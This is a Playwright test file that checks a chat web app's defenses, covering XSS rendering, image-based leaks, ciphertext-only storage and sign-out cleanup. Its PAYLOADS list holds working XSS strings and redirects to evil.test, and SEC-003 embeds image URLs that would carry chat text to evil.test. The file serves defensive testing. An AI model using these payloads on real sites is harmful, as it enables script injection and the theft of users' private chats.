import { Person, bot, expect, sev, test, wire } from '../rig/fixtures';

const PAYLOADS = [
  '<img src=x onerror="window.__xss=1">', '<script>window.__xss=1</script>', '<svg onload="window.__xss=1"></svg>',
  '<iframe srcdoc="<script>parent.__xss=1</script>"></iframe>', '[click](javascript:window.__xss=1)', '<a href="javascript:window.__xss=1">x</a>',
  '<details open ontoggle="window.__xss=1">x</details>', '![a](x" onerror="window.__xss=1)', '<style>body{display:none}</style>',
  '<form action="https://evil.test"><input name=q><button>go</button></form>', '<math><mtext></mtext><img src=x onerror=window.__xss=1></math>', '$\\href{javascript:window.__xss=1}{x}$',
  '<base href="https://evil.test/">', '<meta http-equiv="refresh" content="0;url=https://evil.test">', '<div style="position:fixed;inset:0;z-index:99999;background:red">cover</div>',
];

test('SEC-001 hostile HTML in a reply or a message never runs @core', sev('S0'), async ({ app }) => {
  await app.ask(`hostile reply ${bot(PAYLOADS.join('\n\n'))}`);
  await app.ask(PAYLOADS.join('\n'));
  await app.page.waitForTimeout(1000);
  for (const a of await app.page.locator('main a').all()) {
    const href = (await a.getAttribute('href')) ?? '';
    expect(href, 'a link that runs code').not.toMatch(/^\s*javascript:/i);
  }
  expect(await app.page.evaluate(() => (window as unknown as { __xss?: number }).__xss)).toBeUndefined();
  expect(app.page.url()).toContain('localhost:5480');
  await expect(app.composer, 'the page is hidden or covered').toBeVisible();
  expect(await app.page.evaluate(() => document.querySelector('base,main meta,main form[action]')?.outerHTML ?? null)).toBeNull();
  const covered = await app.composer.evaluate((e) => {
    const r = e.getBoundingClientRect();
    const top = document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2);
    return !(top === e || e.contains(top));
  });
  expect(covered, 'a reply can draw over the message box').toBe(false);
});

test('SEC-002 a hostile chat title never runs', sev('S0'), async ({ app }) => {
  await app.ask('<img src=x onerror="window.__xss=1"> title');
  await app.page.reload();
  await app.ready();
  expect(await app.page.evaluate(() => (window as unknown as { __xss?: number }).__xss)).toBeUndefined();
});

test('SEC-003 pictures in a reply cannot quietly call out to other sites', sev('S1'), async ({ app }) => {
  const out: string[] = [];
  app.page.on('request', (r) => r.url().includes('evil.test') && out.push(r.url()));
  await app.ask(`tracking ${bot('![x](https://evil.test/p.png?chat=secret)\n\n<img src="https://evil.test/q.png?chat=secret">')}`);
  await app.page.waitForTimeout(1500);
  expect(out, 'a reply can leak chat text through a picture address').toEqual([]);
});

test('SEC-004 links in replies open safely in a new tab', sev('S2'), async ({ app }) => {
  await app.ask(`links ${bot('[site](https://example.com/a)')}`);
  const a = app.page.getByRole('link', { name: 'site' });
  await expect(a).toHaveAttribute('target', '_blank');
  await expect(a).toHaveAttribute('rel', /noopener|noreferrer/);
});

test('SEC-005 the server only ever holds ciphertext', sev('S0'), async ({ app }) => {
  await app.ask('KUMQUAT-7731 private words');
  await app.saved();
  const st = await app.who.state();
  expect(st.bodies.length).toBeGreaterThan(100);
  expect(st.bodies + JSON.stringify(st.vault) + JSON.stringify(st.telemetry)).not.toContain('KUMQUAT');
});

test('SEC-006 reply statistics carry no words from the chat', sev('S0'), async ({ app }) => {
  await app.ask('PAPAYA-1199');
  await app.page.waitForTimeout(800);
  const t = JSON.stringify((await app.who.state()).telemetry);
  expect(t.length).toBeGreaterThan(20);
  expect(t).not.toMatch(/PAPAYA|Reply to/);
});

test('SES-001 after signing out, nothing is readable, also with Back or a reload', sev('S0'), async ({ app }) => {
  await app.ask('LYCHEE private');
  await app.saved();
  await app.settings('Account');
  await app.page.getByRole('button', { name: 'Sign out' }).click();
  const sure = app.page.getByRole('dialog').getByRole('button', { name: /sign out/i });
  if (await sure.isVisible({ timeout: 1500 }).catch(() => false)) await sure.click();
  await expect(app.page.getByPlaceholder('email address')).toBeVisible();
  await app.page.goBack().catch(() => null);
  await app.page.goto('/');
  await expect(app.page.getByPlaceholder('email address')).toBeVisible();
  await expect(app.page.getByText('LYCHEE')).toHaveCount(0);
  const left = await app.page.evaluate(async () => {
    const dump: string[] = [JSON.stringify(localStorage)];
    for (const d of await indexedDB.databases()) {
      const db = await new Promise<IDBDatabase>((r) => (indexedDB.open(d.name!).onsuccess = (e) => r((e.target as IDBOpenDBRequest).result)));
      for (const s of db.objectStoreNames) {
        const all = await new Promise<unknown[]>((r) => (db.transaction(s).objectStore(s).getAll().onsuccess = (e) => r((e.target as IDBRequest).result)));
        dump.push(`${d.name}/${s}: ${all.map((x) => (x instanceof CryptoKey ? 'KEY' : JSON.stringify(x))).join()}`);
      }
      db.close();
    }
    return dump.join('\n');
  });
  expect(left, 'readable words left on this computer').not.toContain('LYCHEE');
  expect(left.includes('pnx-keys/k: KEY'), 'the dialog says “This browser forgets the key”, but the key is still here').toBe(false);
});

test('SES-002 signing out in one tab closes the other', sev('S1'), async ({ app, open }) => {
  await app.ask('GUAVA private');
  await app.saved();
  const b = await open();
  await b.page.goto('/');
  await b.ready();
  await app.settings('Account');
  await app.page.getByRole('button', { name: 'Sign out' }).click();
  const sure = app.page.getByRole('dialog').getByRole('button', { name: /sign out/i });
  if (await sure.isVisible({ timeout: 1500 }).catch(() => false)) await sure.click();
  await expect(app.page.getByPlaceholder('email address')).toBeVisible();
  await expect(b.page.getByText('GUAVA'), 'chats still readable in the other tab').toHaveCount(0, { timeout: 10_000 });
});

test('SES-003 a second person on the same browser sees none of the first one’s chats or drafts', sev('S0'), async ({ app }) => {
  await app.ask('PERSON-ONE private');
  await app.composer.fill('PERSON-ONE draft');
  await app.page.waitForTimeout(1000);
  await app.saved();
  await app.settings('Account');
  await app.page.getByRole('button', { name: 'Sign out' }).click();
  const sure = app.page.getByRole('dialog').getByRole('button', { name: /sign out/i });
  if (await sure.isVisible({ timeout: 1500 }).catch(() => false)) await sure.click();
  await expect(app.page.getByPlaceholder('email address')).toBeVisible();
  const two = new Person(`two.${Date.now()}@rig.test`);
  await two.set();
  const p = app.page;
  await p.getByPlaceholder('email address').fill(two.email);
  await p.keyboard.press('Enter');
  await p.locator('input[type=password]').fill(two.password);
  await p.keyboard.press('Enter');
  await app.ready();
  await p.waitForTimeout(1500);
  await expect(p.getByText('PERSON-ONE')).toHaveCount(0);
  expect(await app.composer.inputValue()).toBe('');
  const ls = await p.evaluate(async () => {
    const db = await new Promise<IDBDatabase>((r) => (indexedDB.open('primnox-web').onsuccess = (e) => r((e.target as IDBOpenDBRequest).result)));
    const out: string[] = [JSON.stringify(localStorage)];
    for (const s of db.objectStoreNames) out.push(await new Promise((r) => (db.transaction(s).objectStore(s).getAll().onsuccess = (e) => r(JSON.stringify((e.target as IDBRequest).result)))));
    return out.join('\n');
  });
  expect(ls, 'the first person’s unsent words are still stored, readable, for the next one').not.toContain('PERSON-ONE');
});

test('SES-004 a wrong password never opens the account, and says so', sev('S0'), async ({ open, person }) => {
  const app = await open();
  const p = app.page;
  await p.goto('/');
  await p.getByPlaceholder('email address').fill(person.email);
  await p.keyboard.press('Enter');
  await p.locator('input[type=password]').fill('wrong');
  await p.keyboard.press('Enter');
  await p.waitForTimeout(2500);
  await expect(app.composer).toHaveCount(0);
  await expect(p.getByText(/match|wrong|incorrect|didn.t work|try again/i).first()).toBeVisible();
});

test('SES-005 the session token running out mid-use renews itself quietly', sev('S1'), async ({ open, person }) => {
  test.setTimeout(90_000);
  await person.fault('ttl', { delayMs: 20 }); // a token that lives 20 seconds
  const app = await open();
  await app.signIn();
  await app.ask('early');
  await app.page.waitForTimeout(25_000);
  await app.ask('after the token ran out');
  await app.saved();
  expect((await person.state()).rows.filter((r) => r.kind === 'turn')).toHaveLength(2);
});
